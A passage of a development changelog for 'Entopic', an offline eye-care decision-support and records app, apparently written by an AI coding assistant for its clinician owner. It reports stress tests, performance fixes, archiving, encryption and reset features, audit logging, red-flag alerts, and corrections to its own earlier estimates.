- `Infinity`, `NaN`, 1e400 in measurements; dates in the year 275760; a
  megabyte of free text; regular-expression bombs — no nonsense number ever
  reached the screen.
- The same record scored **identically 20 runs in a row**.
- Archiving never lost a visit, never archived a patient's only visit, never
  overwrote a live record, and rejected every forged or tampered archive file.

**Six of my twelve "failures" were my own mistakes.** The most instructive: I
asserted a hypopyon red flag by inventing a field name that doesn't exist, got
no alert, and briefly had a critical safety failure that was pure fiction — the
real input path works, and always did. I've left that noted in the harness so
the next person doesn't repeat it.

1,070 tests pass. The app runs offline; I checked it in a real browser rather
than assuming.

---

## 2026-08-08 — The app took 12 seconds to appear offline. It now takes 64 ms.

**This is the one that matters, and six rounds of audits missed it — including
mine.**

On a laptop with no internet — the situation Entopic is *built* for — the
screen stayed blank for **twelve and a half seconds** before the sign-in box
appeared. Measured, not estimated.

The cause was a single line loading the fonts from Google. A stylesheet from
another website blocks the page from drawing until it arrives, and with no
internet it doesn't arrive — the browser just waits for it to give up.

Every audit so far, mine included, asked "does the diagnostic engine touch the
internet?" The answer was always no, and it was always true. **Nobody asked
whether the page did.** The engine was never the problem; getting to it was.

Fixed: the fonts now load in the background instead of holding everything up.
Offline they simply never load and you get a slightly different typeface — a
trade I'd make every time against twelve seconds of blank screen.

    before: 12,600 ms to first paint
    after:       64 ms

There's a test now that fails the build if anyone adds another blocking
external file to the page.

---

**The app is dramatically faster with a large record set.**

> **⚠ SUPERSEDED the same day — see the entry above.** The speed-up described
> here was **removed** after the stress harness showed it could make the app
> report a record as saved when the save had failed. The measurements below are
> accurate; the change they justified was withdrawn. Left in place rather than
> deleted, because you may have read it and acted on it.

I measured the storage layer properly with a benchmark you can re-run
(`node tools/bench/storage-bench.js`). At 9,000 visits:

| | before | after |
|---|---|---|
| opening the patient list | 284 ms | 0.012 ms |
| loading one patient's visits | 245 ms | 0.66 ms |
| finding a patient's last visit | 239 ms | 0.50 ms |
| saving | 962 ms | 267 ms |

The cause: **every single read re-parsed the entire clinic.** Just saving one
visit did it twice. The fix remembered the last parse and re-used it, and
noticed immediately if another browser tab changed anything. *(This is the part
that was withdrawn — re-using the parse meant re-using the same copy, which is
how a failed save could still read back as saved.)*

That change also uncovered a genuine bug that had been sitting there: the
migration system took its "undo" snapshot in a way that pointed at the live
data rather than copying it, so a failed migration would have restored the
damage instead of undoing it. Fixed.

---

**A correction, and it's an important one.**

I told you localStorage runs out at around **9,000 visits, in about four
years**. I measured it: it's **~1,900 visits**.

For a two-clinician practice seeing twenty patients a day, that's **under six
months**, not four years. My estimate was wrong by nearly five times, and it
changes what archiving is for: not a nice-to-have for the future, but the first
thing a real clinic will actually need. It's built and it works — you'll just
need it sooner than I said.

---

**The three things I'd promised are done too.**

- **Encryption is now offered when you create a clinic** — the one moment it's
  free, before there's anything to convert. If a clinic already exists and is
  unencrypted, a banner says how many records are exposed and comes back each
  session. I still can't switch it on for you; it needs a passphrase, which
  needs a person.
- **"Sign out everywhere" exists.** One click revokes every device. It tells
  you honestly if the server didn't confirm, because a revocation you believe
  worked and didn't is worse than none.
- **Attachments and backup exports** were closed in the last entry.

---

**The verdict on scale, in plain terms.**

- **100 clinics — yes, today.** Nothing I measured comes close to a limit.
- **1,000 clinics — yes**, with archiving switched on by default.
- **10,000 clinics — the software could; one person couldn't.** The
  engineering is maybe 400 hours. Supporting 10,000 practices is a team.
- **100,000 — no, and not because of the code.**

**What breaks first:** the device running out of room, at ~1,900 visits.
**What never will:** the diagnostic engine. It runs in **0.44 milliseconds**
and would still take 0.44 ms with a million records on the device. The most
clinically important part of the system is the least fragile — which is the
right way round, and wasn't luck.

**Overall performance and reliability: 7.0 / 10.** The weakest area by far is
**observability — 3/10**: there is no timing instrumentation anywhere, so if a
clinic tells you "it got slow", nobody can find out why. That's ~80 hours and
it's what I'd do next after archiving.

1,067 tests pass; audit 0 FAIL.

---

## 2026-08-07 (final) — ADR-011 decided; old records have somewhere to go

**ADR-011 is decided.** It sat open for eight phases because it looked like a
question only a lawyer could answer. That was the wrong way to see it, and
seeing why is the whole decision: there are **two** questions hiding in it.

*"Is Entopic a regulated medical device in India / the EU / the US?"* is a legal
question. I can't answer it, you can't answer it, and the ADR deliberately
doesn't — there's now a test that **fails the build if that document ever
asserts one**, for the same reason we never invent a citation.

*"How should we build it, given we don't know?"* is an engineering question, and
waiting was quietly costing you money. The expensive part of medical-device
regulation isn't the paperwork at the end — it's the evidence you can only
create **as you go**: why each decision was made, what was tested, what
changed and when. If it turns out later that the rules apply, that evidence
can't be back-filled. The work gets done twice.

**So the decision is: build to that standard now, claim nothing, and never ship
anything that closes off the easier answer.**

Eight things Entopic already does are now **invariants it isn't allowed to
lose** — you can always see why a condition was suggested; the same findings
always give the same answer; no AI anywhere near the diagnosis; it never acts
on its own (never prescribes, refers, orders or notifies); the "advisory only"
wording survives into printed reports; red flags can't be switched off; nothing
diagnostic is ever addressed to a patient; and unverified content always looks
unverified.

Each is pinned by a test. They came from clinical-safety thinking, not
regulatory thinking, which is exactly why they're real. **The practical effect
for you: auto-referral, patient-facing summaries with a differential in them,
and AI-written impressions are now decisions you make deliberately, not things
that can slip in.**

The one gap I won't paper over: **394 of 394 conditions are still clinically
unverified.** No amount of engineering discipline substitutes for evidence that
the differential is right. That is your work, and it's now the largest single
thing standing between Entopic and a hospital.

---

**Old records finally have somewhere to go.**

This was the one I told you I hadn't built. Your browser runs out of room at
roughly 3,000 patients, and a busy practice gets there in about four years.
Since last time the failure is loud instead of silent — but you'd still have
been stuck, because there was nowhere to put anything.

Now: **Archive older records** in the admin panel. It moves completed visits
older than your chosen cut-off (default 3 years) into a file you keep.

**It is a move, not a deletion, and the code is built that way round.** The
file is written, then read back, then checked visit by visit — and only *then*
are the records removed from the device. If that check fails for any reason,
**nothing is removed**. Import the file and everything comes back in full.

**Your charts don't get holes in them.** An archived visit still shows in the
patient's history with its date, the leading impression, and whether it raised
a red flag — plus which file the rest is in. A chart with three silent years
missing reads as continuous care where there wasn't any; that's a misleading
clinical document and I wasn't willing to create one. The markers are about
1/40th the size, so you get the room without losing the story.

**Never archived:** a visit still in progress; a patient's most **recent**
visit, whatever its age, because that's the baseline you compare the next one
against; anything inside your cut-off; and nothing at all while a store is
damaged or the vault is locked — you can't safely remove what you can't read.

The cut-off can't go below one year. Retention periods are a legal matter and
in some places disposal isn't allowed at all, so this only ever moves records
into a file you hold.

---

**Two security items closed.**

**Your backup export is now encrypted by default.** It asks for a passphrase
first. The backup file is the copy most likely to end up on a USB stick or in
an email, and it was the one with no protection on it. Plaintext is still
available — you'll need it if you ever move to another system — but it now
takes a second, explicit confirmation that says in plain words that anyone
opening the file can read every patient's record, and it goes on the audit
trail.

**Attachments are checked properly.** I overstated this last time — there *was*
already a size limit and an empty-file guard. What there wasn't: any check of
what the file actually is. The "images and PDFs only" on the file picker is
just a hint the browser ignores if you drag a file in. Now there's a proper
allow-list, plus a check of the file's own first bytes — so an HTML file
renamed `report.pdf` is caught, which neither the name nor the browser's
file-type would have caught. Both checks run **before** anything is stored, so
a refused file never reaches your device, a backup, or the cloud.

---

**What I have NOT done, so you know where you stand.**

Four things from my own list remain open, and I'd rather name them than let
them look finished:

1. **Encryption at rest is still off by default.** I can't switch it on for you
   — it needs a passphrase, which needs you. This is my #1 launch blocker and
   the right fix is to make it part of setting up a clinic rather than
   something you have to go and find.
2. **Still no "sign out everywhere".** If a token is stolen, containment is
   still changing a password and waiting.
3. **`loadVisits()` still reads every visit on every call.** Archiving raises
   the ceiling; it doesn't make each read cheaper. That's a speed problem, not
   a data-loss one, but it will show up at a few thousand records.
4. **No privacy notice, no retention schedule, no DPIA.** These are documents
   and decisions rather than code, and they're what a hospital asks for first.

1,046 tests pass; audit 0 FAIL.

---

## 2026-08-07 (later) — An admin can now rescue a forgotten passphrase; security audit

**First, a correction.** In the backend report I told you the vault had **no
recovery at all** — that a forgotten passphrase destroyed the records
permanently. That was wrong, and I should have checked before writing it.
Entopic has *always* printed a recovery code when you turn encryption on, and
that code has always opened the vault. If you wrote yours down, a forgotten
passphrase was already survivable. I am flagging this rather than quietly
fixing it because you might have made a decision based on what I said.

**What genuinely did not exist is what you asked for: an administrator reset.**

It exists now. Think of it as three keys to the same lock:

1. **The passphrase** — day to day.
2. **The printed recovery code** — if the passphrase is forgotten.
3. **A clinic master password** — new, and off unless you switch it on.

An administrator enters the master password and a new passphrase on the lock
screen, and the user is back in. **No records are re-encrypted**, so it is
instant and cannot half-finish. The user is then required to set their own
passphrase, and can change it as often as they like afterwards — exactly as you
described it.

**What it costs you, said plainly, because the app says it too.** Once you enrol
an administrator, whoever holds that master password **can read every record on
that device**. There is no way to have "can reset but cannot read" — resetting
means being able to unwrap the key, and unwrapping the key means being able to
decrypt. So:

- It is **off unless you turn it on**, per device.
- Turning it on **requires the user's own passphrase**, so nobody can add
  themselves to a vault they could not already open.
- The master password must be **16+ characters** — it now protects more than
  the passphrase it overrides.
- **A reset does not open the vault.** It hands back a working passphrase and
  stops. Whoever then signs in is recorded as themselves.
- Enrolment, every reset, and **every failed attempt** go in the audit trail.
- The user can withdraw it at any time with their own passphrase.

**Treat the master password as the most sensitive thing the practice holds**,
and make sure more than one person has it.

---

**Backups now happen by themselves.**

The biggest remaining way to lose everything was simply forgetting. Entopic now
keeps seven rolling snapshots on the device automatically.

**But it is honest about what that is worth.** A snapshot on this device
protects you against a bad write, a failed update, or a mistaken deletion. It
protects you against **nothing** if the laptop is stolen or dropped. So the app
tracks, separately, how long it has been since a backup actually *left* the
device — and says so in plain words when that gets stale. Taking a snapshot
does not reset that clock; only a real export does.

**Your records now stop losing arguments to a slow clock.** If one machine's
clock was an hour behind, its records quietly lost every conflict to an older
version from another device. The server now stamps the time itself, so one
clock decides instead of every device having its own opinion. (This is in
`db/migrations/005_sync_integrity.sql` — it needs running on your Supabase
project; the file lists exactly what to check afterwards.)

---

**The security audit, and the honest headline.**

Entopic records who *opens* a chart. Until today it recorded nobody **changing**
one — not a prescription, not a diagnosis, not a management plan. For a
clinical record that is the wrong way round: reading is a privacy question,
changing is the accountability question, and it is what a complaint or a
coroner actually asks about.

That is now recorded, including the case that matters most: **altering a visit
you had already marked complete** is logged as an amendment and says so. What is
recorded is *which field* changed — never the values, because the audit log is
not the right place to keep a second copy of the prescription.

**Overall security score: 5.6 / 10 against what a hospital needs.** The pattern
throughout is consistent: **what has been built is built well; what is missing
is missing entirely.** That is much better than half-built controls — there is
nothing here to unpick.

**Genuinely strong:** no third-party code runs in the app at all (the supply
chain attack that has hit most healthcare front-ends has no way in); real
end-to-end encryption, so Supabase cannot read your patients' data; the LLM
firewall is *measured* by a test, not just asserted; clinic-to-clinic isolation
is enforced by the database, not by the app.

**The four things I would fix before selling to anyone**, all weeks not months:

1. **Encryption is off by default.** The best protection in the product is one
   a clinic has to go and find. Opt-in security is a feature nobody used.
2. **The default backup export is unencrypted** — the file most likely to end
   up on a USB stick or in an email is the one with no protection on it.
3. **There is no "sign out everywhere".** If a token is stolen, containment
   means changing a password and hoping.
4. **Roles are cosmetic locally.** They decide what the screen shows, not what
   the data allows. Clinic-to-clinic isolation is real and server-enforced;
   student-versus-clinician is not. That is the right one to have got right
   first, but it needs fixing before a multi-user clinic.

**⚠ Still yours, and now the oldest open item:** ADR-011, the regulatory
classification. It decides *which rules even apply* to everything above — and
every compliance answer I can give you is conditional on it.

Five documents in `docs/`: threat model, security architecture and scorecard,
compliance gap report, incident response playbook, and the ranked Top 200.

971 tests pass; audit 0 FAIL.

---

## 2026-08-07 — Backend audit: five ways data could go wrong, closed

**The app told you a visit was saved when it was not.**

This is the one that matters. Entopic has an unusually good protection: if a
record store is damaged, it *refuses to write*, so the damaged data cannot be
overwritten and can still be recovered. That protection works — I corrupted a
store in a real browser and no records were destroyed.

But nothing was telling you. The save indicator flashed exactly as it always
does. A clinician working on a device whose writes were blocked would have been
actively reassured, and would have carried on for the rest of the consultation
believing their work was being captured.

Now: a red banner that says **THIS VISIT IS NOT BEING SAVED**, what the problem
is, that your existing records have *not* been altered, and what to do. It stays
until a save actually succeeds — it is not a toast that fades, because the
problem does not fade.

And **a visit whose data did not save can no longer be marked complete.** A
record saying the consultation is finished, missing everything typed after the
writes started failing, with an audit entry claiming completion, is a worse
thing to have in a chart than an unfinished visit.

**A deleted patient could come back from the dead.**

Deletes were queued in memory only. Delete a patient, close the tab within a
second, and the delete never reached the server — so the next time another
device synced, the patient reappeared. Every other piece of sync state can be
recalculated from the records themselves; a delete cannot, because the record is
already gone. It is the one thing that had to be written down and was the one
thing that was not. Now it survives a crash, and a second delete made while the
first is still being sent is no longer thrown away.

**A growing clinic would have silently stopped receiving its own records.**

The app asked the server for "all visits" with no limit. Servers cap that. Past
the cap, the server returns the first page and says nothing the app was looking
at — so a practice that grew past it would keep working, keep syncing, and
quietly stop seeing part of its own record on that device. No error. Now it
fetches in pages until there are none left, and if it cannot finish it says so
instead of pretending.

**There was no way to change the shape of stored data safely.**

Over ten years an EMR's data format changes many times. There was no mechanism
for that at all — no record of what shape a device's data was in, and three
one-off patches scattered through the code. Each was careful; together they were
a pattern with no floor under it.

There is now a proper migration system: it takes a snapshot before touching
anything, applies each change exactly once, **undoes the whole batch if any part
fails**, and refuses to run at all on a damaged store or a locked device rather
than guessing. It ships with **zero migrations**, deliberately — inventing one
to prove the mechanism works would mean changing real clinical records to
exercise test code, which is exactly the trade the thing exists to refuse.

**Four documents, and an honest scorecard.**

`PHASE5_BACKEND_ENGINEERING_REPORT`, `PHASE5_STORAGE_RELIABILITY_REPORT`,
`PHASE5_SYNCHRONISATION_VALIDATION_REPORT`, `PHASE5_DISASTER_RECOVERY_MANUAL`,
plus the ranked Top 200.

The overall score is **6.3 / 10 against what a hospital needs** — which for a
solo-founder product is genuinely good, and I have written it against the
harder standard on purpose. The answers to the four questions:

- **Real patient records?** Yes — once backups are automatic and the vault
  passphrase question has an answer.
- **Paying clinics?** Yes, solo and small group, today.
- **University hospitals?** For teaching, yes. For their clinical records, no —
  they will ask for SSO, MFA, retention policy and a regulatory classification
  in the first meeting.
- **Nationwide?** No, and it should not try. That is a different company.

**The two things I would fix next, and why they are not the ones you would
guess.** First: **backups are entirely manual.** They are complete, and the
restore is careful — but if nobody presses the button and the device dies, the
practice's whole record is gone. Second: **the device runs out of room at
roughly 3,000 patients.** The failure is now loud rather than silent, but a busy
practice reaches it in about four years and there is nowhere for old records to
go. Neither is glamorous; both are what actually ends a clinic's data.

**Also fixed:** the visit and patient save functions now report whether they
worked (they used to swallow it, which is how the first bug survived); a
successful delete-push now clears only the deletes it actually sent; and
`cloud-sync.js` was split in two because it had grown two jobs — talking to the
server, and deciding which version of a record wins. Nothing was rewritten in
the move.

**⚠ Your decision, and it should be made before the vault is recommended to
paying clinics:** a forgotten vault passphrase destroys every record on that
device, permanently, with no recovery. That is the correct cryptographic
property and a catastrophic operational one. A printed recovery code, an
escrowed key, or a second admin's key would each fix it and each weakens the
"nobody but you can read your data" promise differently. That is a business
call, not an engineering one.

921 tests pass; audit 0 FAIL.

---

## 2026-08-03 — The engine's own numbers made visible; what changed; replay

**Every number that decides a differential is now on a screen you can read.**

The engine contained 129 numeric comparisons. Most are structural — array
bounds, loop limits. But 40 of them are clinical decisions written as
JavaScript: 21 mmHg, 520 µm, −6 dB, a cup-to-disc of 0.6. Each one changes
which conditions appear. When you signed off conditions you were not signing
off any of these, and you had no way to look at them. They were the least
reviewed and most load-bearing numbers in the product.

They now live in `knowledge/clinical-thresholds.js`, each stating what it means
in plain clinical language, its unit, whether the comparison is "greater than"
or "greater than or equal", which tokens it produces, and — where it matters —
what is *wrong* with it. Some of those notes are uncomfortable and are meant to
be: OCT RNFL thinning also asserts a visual **field** defect that was never
tested; one number serves both exophoria and esophoria at near, which are not
clinically equivalent; the lens grading infers that you have *symptoms* from a
*sign*. You can see all of that now, in the Admin panel under "📐 Clinical
thresholds".

**Nothing changed value.** Every number is a straight transcription of what the
engine already did, and the clinical vignettes passed untouched. Moving them
does not make them right — it makes them visible, so they can be made right.

**No source is cited on any row, deliberately.** Several of these are numbers
you would recognise instantly, and it would be easy to attach a plausible
guideline name to each. That is exactly the mistake this project has already
made once. A citation nobody read is worse than none, because it stops the next
reader checking. A source appears when you read one.

**The panel now tells you what your last entry did.**

The engine re-runs every time you touch a field and the advisory panel silently
redraws. A condition could go from fourth to first, or vanish, between two
keystrokes, and nothing said so. Now it says "Adding light sensitivity moved
Anterior Uveitis 4th → 1st".

It can say *moved* rather than *happened to move* for a specific reason: the
engine always gives the same answer for the same findings, so when exactly one
finding changed, that finding is provably the cause. When you change several at
once it drops to "Since your last entry…" and blames nothing. That distinction
is enforced in code, not left to wording.

**Driving the real app caught a bug my own tests missed.** The urgent banners
include their match strength — "(match 17)". Comparing alerts by their text
meant one alert whose score drifted two points read as an alert *lost* plus an
alert *gained*, and "No longer showing" is the loudest line the panel has. That
is alert fatigue manufactured out of nothing. Alerts are now compared by
identity; an urgent condition sliding off the list is a quiet warning, while a
red-flag rule that stops firing stays loud; and each condition is mentioned
once rather than once per mechanism.

**You can now ask what a knowledge-base update did to patients you have already
seen.**

Until now, updating the knowledge base was an act of faith. "⏱ Knowledge drift"
in the Admin panel re-runs completed visits through today's engine using the
findings recorded at the time, and reports what comes out differently. Nothing
is changed and no record is rewritten. The number shown first, on its own, is
the only one that changes what you do next: **red flags that would no longer be
raised.**

**It is honest about what it cannot do.** It cannot run the *old* knowledge
base — nothing on the device keeps old versions. So it does the reverse and
labels it: old findings, today's knowledge, both version numbers on screen. If
the version is the same and the answer is different, that is not drift — it
means the record and the software disagree, and it says so.

It separates two kinds of change, because only one of them is something I did to
the software: **derivation** drift means the same findings now produce different
engine tokens — a rule or one of those clinical thresholds moved — and
**knowledge** drift means the tokens are identical and the conditions changed.
"The differential changed" is not actionable; "the IOP threshold moved and that
is why" is.

**Red flags: every alert this product can show is now in one list.**

The Phase 2 safety review found that the red-flag rules — unlike the knowledge
base — were `if` statements no clinician could see. `knowledge/red-flags.js`
declares all 18: what fires each one, the exact words you see, its level, and
which threshold it compares against. Visible under "🚩 Red flags".

**I deliberately did not follow that review's own recommendation.** It said
"move the red-flag rules into data". That would have been a safety regression.
Red flags must be un-suppressible, and making them data creates a way to lose
one — a corrupt file, a stale sync, a mistaken edit. The rules stay in the
engine where nothing can unload them; the register describes them; and a test
fails if either side changes without the other. You get reviewability without
buying a new way to fail.

**Two smaller safety items closed.**

The medication alerts now state their own limit: individual drugs' ocular
effects only, **no drug–drug or drug–condition interaction checking**. Saying so
*is* the safety feature — watching a drug list produce alerts makes it
reasonable to assume the drugs that produced none were checked and cleared.

And a finding recorded against neither eye is now flagged. On screen it looks
complete; in the record and in a referral letter it is not, and the reader
cannot recover which side it was. It asks rather than asserts, because a few
findings genuinely are not lateralised.

**Divergence from `ARCHITECTURE.md`:** the red-flag register is documentation
that the engine never reads, rather than the data-driven rule engine the Phase 2
register recommended. Reasoning above; recorded in that register too.

**Still yours to decide:** all 48 thresholds and all 18 red-flag rules are
`UNVERIFIED`; the confidence band *words* ("High" reads as certainty when it
means "matched most of what we asked for"); whether a structural OCT
measurement should assert a functional field defect; and whether one number
should serve both exo and eso phoria.

887 tests pass; audit 0 FAIL.

---

## 2026-08-02 — Phase 4 fixes: the alert gap closed, contradictions caught

**Every urgent condition now raises a banner — 63 of 63, up from 12.**

The gap I measured last entry is closed. Chemical Eye Burn, Open Globe Injury,
Retinal Detachment and 48 others could reach your differential with no Clinical
Alerts banner at all. They now raise one, stating the match strength so you can
triage between "this is very likely" and "this is on the list".

**The harder half was not creating alert fatigue**, and I measured that too: six
routine presentations — dry eye, refractive, allergy, asthenopia, floaters, red
eye — produce **zero** urgent banners. The easy version of this fix would have
put a red banner on every visit, which trains you to dismiss the one that
matters.

The 17 hand-written rules stay exactly as they are and keep their place at the
top. They fire on a *symptom*, before any condition is scored — earlier, and
better worded. The new derived rule is a floor beneath them, not a replacement.

**One number is yours to set.** `DERIVED_ALERT_MIN` decides how plausible an
urgent condition must be before it warns. I defaulted it to the same threshold
that decides whether a condition is shown at all — if it's confident enough to
display, it's confident enough to warn. That's an engineering default, not a
clinical finding, and the two knobs are deliberately separate so you can raise
the alert bar without hiding conditions from the differential.

**Contradictions are now caught.** The old checker looked at each value alone: is
this IOP plausible, is this axis in range. It could not see that a cylinder of
−1.25 with a blank axis is not a prescription — both halves look fine
individually.

Two classes, and the distinction is deliberate. **Errors** are definitional: a
cylinder with no axis, a prism with no base, a section recorded normal that also
carries findings, acute onset with a chronic course. **Questions** are clinical
judgement: a reading add at 14, pinhole improving with no gain in best-corrected,
both eyes identical across three fields. Each question names the legitimate
reasons, because you may well have one.

It never blocks entry, never edits a value, and never reaches the engine — a
contradiction is information for you, not a decision. And the tests that matter
most are the ones proving it stays quiet: an ordinary prescription, a plain
spherical prescription, an empty visit all raise nothing.

**The engine now says why it force-surfaced something.** "Shown because: Flashes
+ floaters → retinal tear / detachment" appears under the condition. It was
always computed — it was appended to the end of a string nobody reads. It's the
difference between "the engine listed retinal detachment" and "the engine listed
it *because of what you recorded*".

Two things caught by my own tests: a fixture I wrote was itself contradictory
(cylinders with no axis), and the checker flagged it — which is exactly its job.

812 tests pass, audit 0 FAIL.

## 2026-08-02 — Phase 4: the reasoning engine audited

Four documents. The engine is the strongest part of Entopic by a clear margin —
**8.0/10** — and one finding matters more than the rest.

**Your red-flag banner covers 12 of your 63 urgent conditions.**

Measured by feeding each urgent condition its own required findings and counting
alerts: 12 raise one, **51 do not**. The silent ones include Chemical Eye Burn,
Open Globe Injury, Retinal Detachment and Microbial Keratitis.

I want to be exact about what this does and does not mean, because the alarming
version would be wrong. For a chemical splash the panel shows **"Chemical Eye
Burn · URGENT"** as the leading impression — you are not blind to it. What never
appears is the dedicated **Clinical Alerts** banner at the top, the one designed
to be un-missable.

The cause is the same drift I have found three times now in this codebase: two
mechanisms that should agree, maintained separately. The alerts are 17
hand-written rules; the urgent flag is a field on 63 conditions. Nothing connects
them and nothing notices.

The fix is to derive a floor from the knowledge — any urgent condition scoring
above a threshold raises an alert naming itself — **in addition to** the 17
hand-written rules, which fire earlier and must stay. About 24 hours. The
threshold is your judgement.

**What is genuinely excellent**, and measured rather than asserted: the engine
is deterministic (20 identical runs, byte for byte), it explains every
differential (100% carry what matched, what is missing, what argues against),
and it **refuses to guess** — an empty visit and age alone both produce zero
differentials. That last one is the hardest behaviour to build and the easiest to
destroy, and it is written into the rule manual as something that may never
change without a recorded decision.

**Also found:** 129 hardcoded numeric thresholds live in the engine rather than
in reviewable knowledge — so signing off 394 conditions does not sign off the
numbers that decide when a measurement counts as abnormal. And nothing flags
contradictory data: a visit recording both acute onset and chronic course scores
through it silently.

**The validation manual says the thing worth repeating:** 779 automated tests
prove the arithmetic, the determinism and the safety separation. **Not one of
them establishes that a single differential is clinically correct** — that needs
a clinician, and it is not something software can assert about itself.

It also sequences the work: reviewing the **109 common conditions and the 63
urgent ones is about nine hours** and covers the overwhelming majority of real
encounters plus every red flag. The remaining 222 are the long tail.

**On AI** — the strategy is one line: keep the engine deterministic, and use AI
to check itself against it. Every serious clinical AI problem is solved by having
a deterministic core to verify against, and you already have one. The strategic
error would be treating it as the old thing AI replaces. It is the asset.

779 tests pass, audit 0 FAIL. Nothing in the engine was changed.

## 2026-08-02 — Built: your own conditions, wired into the engine (stages 1–3)

You can now write down a pattern you recognise, wire it to findings, watch it
behave, and see what it would have done to your own past visits — before saving
anything.

**The safety guarantee is structural, not a rule.** The engine ranks one list,
so simply adding your condition to it would let an "evening dryness" pattern
requiring flashes and floaters out-score retinal detachment and push it off the
screen. Instead the engine now scores your conditions in a **separate pass** and
places them **below every reviewed condition**, always. Verified in a browser: a
condition deliberately built to win, scoring 0.6, renders last — beneath a
retinal detachment scoring zero. They are never compared, so yours can never win.

**Urgent flags: you decided yes, and I built it your way.** I'd recommended
against it. You overruled me, which is your call — a clinician who recognises a
genuine local emergency should be able to act on it. It ships with the
mitigations I proposed alongside that concern: your urgent flag **adds** an
alert and never replaces one, core alerts are computed first and independently,
it appears labelled **"YOUR ALERT … not clinically reviewed"** with your name, it
requires you to say why, it auto-submits for review, and it's written to the
audit trail.

**Three things you can never do**, because each could hide a red flag: use
exclusions (the only rule that removes a condition from a differential — it's
stripped on save, not just refused), reuse the name of a shipped condition, or
edit reviewed content. Wanting to change a shipped condition is legitimate — it
becomes a proposal, not a local override.

**The preview, which is the part that prevents harm.** Beyond the wiring map and
the live test bench, there's now: *"Checked your last 200 completed visits. This
would have appeared in 34, and in 6 it would have scored higher than the
diagnosis you recorded at the time."* Then you can look at those 6. It reports
counts and never a verdict — whether 34 is too many is your judgement, not the
software's.

To make that honest, the engine now **stores the findings each visit was scored
from**. Without it the preview would have to re-derive them using today's rules,
which answers a different question and drifts as the knowledge base changes.

**Three real bugs the new tests caught in my own code:** deleting, submitting and
reviewing a condition all mutated a freshly-parsed copy and then saved a re-read
one, silently discarding every change.

779 tests pass, audit 0 FAIL.

## 2026-08-02 — Design: user-authored conditions (exploration, nothing built)

`docs/DESIGN_PERSONALISED_CONDITIONS.md`.

Your idea is the right one, and it is the most important product idea in the
project so far. It is also the most dangerous thing that could be built into
Entopic, and the whole difference is the safety model.

Worth noting: you have independently arrived at the contribution workflow I
designed in the Phase 3 Governance Manual, from the opposite direction. I got
there from "how does a knowledge base scale past one author?"; you got there
from "how does a clinician make this fit their practice?" That they converge is
a good sign it is the correct shape.

**The risk that shapes everything.** The engine ranks one list from one array.
Append a personal condition and it competes directly with core conditions — so a
clinician's own "evening dryness" pattern could out-score retinal detachment and
push it below the fold. Nobody would have done anything wrong, and a detachment
would be buried.

**The fix is structural, not disciplinary.** Run the engine twice — once over
core knowledge, once over the overlay — and merge with every core urgent
condition on top, always. A personal condition then cannot mathematically
outrank a red flag, because they are never ranked against each other. Costs
0.7 ms.

Also proposed: overlays may only ADD, never delete or exclude; users may never
set an urgent flag (that is a safety claim, and the governance manual says
safety changes are never delegated); every overlay condition is permanently
badged as unreviewed; and every visit records which knowledge produced its
differential, so a differential from two years ago can still be explained.

**The best part of your idea is the preview, and I would push it further.**
Beyond the wiring map: run the new condition against the clinician's own last
200 visits and tell them "this would have appeared in 34 differentials, and in 6
of those it would have ranked above what you actually diagnosed" — then let them
click through those 6. That is computable from data already stored, needs no new
capture, and turns an abstract edit into evidence about their own practice
before anything is saved.

~250 hours across four stages. Stage 1 (the safety foundation, no UI) is worth
doing first even if everything else waits.

**Three decisions are yours** and are listed at the end of the document: whether
to build it, whether to start personal-only, and whether a clinician may ever
set an urgent flag. **Stage 4 — publishing user-authored diagnostic logic to
other clinics — should not ship before ADR-011 has an answer**, because that
activity is precisely what determines how the product is regulated.

Nothing was built. 747/747 tests pass, audit 0 FAIL.

## 2026-08-02 — Structural gaps closed, education tier, and the knowledge audit

**Your ADR-012 decision is recorded**: hybrid self-serve provisioning now,
managed multi-tenant later. The record also lists the four things we must do
*now* so switching stays cheap — chiefly, don't hard-code single-clinic
assumptions, and keep the research corpus tenant-tagged.

**"Not assessed" is now a real clinical statement.** A blank field used to mean
three different things: examined and normal, deliberately skipped, or forgotten.
In glaucoma follow-up "gonioscopy not performed" and "gonioscopy normal" are
very different, and the record couldn't tell them apart. Four states per
section, "not done" carries a reason, and it's written to the audit trail —
choosing not to examine something is a clinical decision. The report now says
what was assessed, what was declined and why, and what has no record either way.

Two rules keep it safe: findings always outrank the flag, so a stale flag can
never hide something that's actually in the record; and the engine never reads
it, because "I didn't look" must never become "I looked and it was fine".

**Trends.** IOP, cup:disc, visual-field MD and RNFL over time, on the patient
chart. Drawn as plain SVG with no libraries, so it works offline. It shows the
numbers and stops — it does **not** tell you whether something is progressing.
That's a clinical judgement and getting it wrong in either direction is a safety
event. Missing measurements are skipped, never plotted as zero.

**A correction to my own Phase 2 review.** I reported "a follow-up starts blank".
That was wrong — it already carried history forward. The real problem was worse:
the copy was invisible, so a year-old medication list appeared as today's record.
It's now per-field and marked as carried, so you can see it and confirm it. And
examination findings never carry — not IOP, not VA, not slit lamp. Those are
measured today or not at all.

**The differential stops overstating itself.** A routine dry-eye case returns
three conditions scoring *exactly* the same; shown as a numbered list, the first
read as "most likely" when the engine was saying it can't separate them. Ties are
now shown as ties. And the number is no longer a percentage — it's a match score,
nothing has calibrated it against outcomes, and "75%" reads as a claim we haven't
earned.

**Education tier: competency framework and supervisor sign-off** — the two things
blocking a university adopting this. **It ships with an empty framework on
purpose.** I don't know the NCAHP competency list, and inventing one would be
worse than shipping none: a programme would assess students against a standard
corresponding to nothing they're accredited against. Faculty import their real
one. A student's claim is never an achievement until a supervisor signs it, and a
supervisor can agree a *different* level — that disagreement is the assessment.
The logbook carries no patient identifiers, because it travels outside the clinic.

**Phase 3 knowledge audit** — four documents. The headline: **not one of the 394
conditions carries any citation, source or reference.** Zero. The knowledge base
cannot answer "why does this rule exist?" for anything it contains. One file of
twenty-one does it properly (the AREDS scale, with DOI and the verbatim source
sentence) and that's the template everything else should follow.

The structure is otherwise genuinely clean: no duplicate conditions, no
unregistered tokens, complete ICD and narrative coverage, no contradictions
found. Nothing needs rewriting — the work is additive.

Knowledge score **5.8/10**, roughly 40% of the way to world-class. Two holes
dominate: no evidence layer, and no clinical verification.

**A caution about my own work.** Six of my measurement scripts produced
confident, entirely false findings this session before I checked them. The worst
concluded that 23 conditions — including Chemical Eye Burn and Open Globe Injury
— could never fire. I ran the engine before writing it down. They fire correctly;
my scan had simply missed a file. Had I reported it you'd have spent a day
investigating working emergency logic. Every number in these documents survived
that check, and the false finding is recorded so nobody re-derives it.

742/742 tests pass, audit 0 FAIL.

## 2026-08-01 — Phase 2: clinical review, and two more real bugs fixed

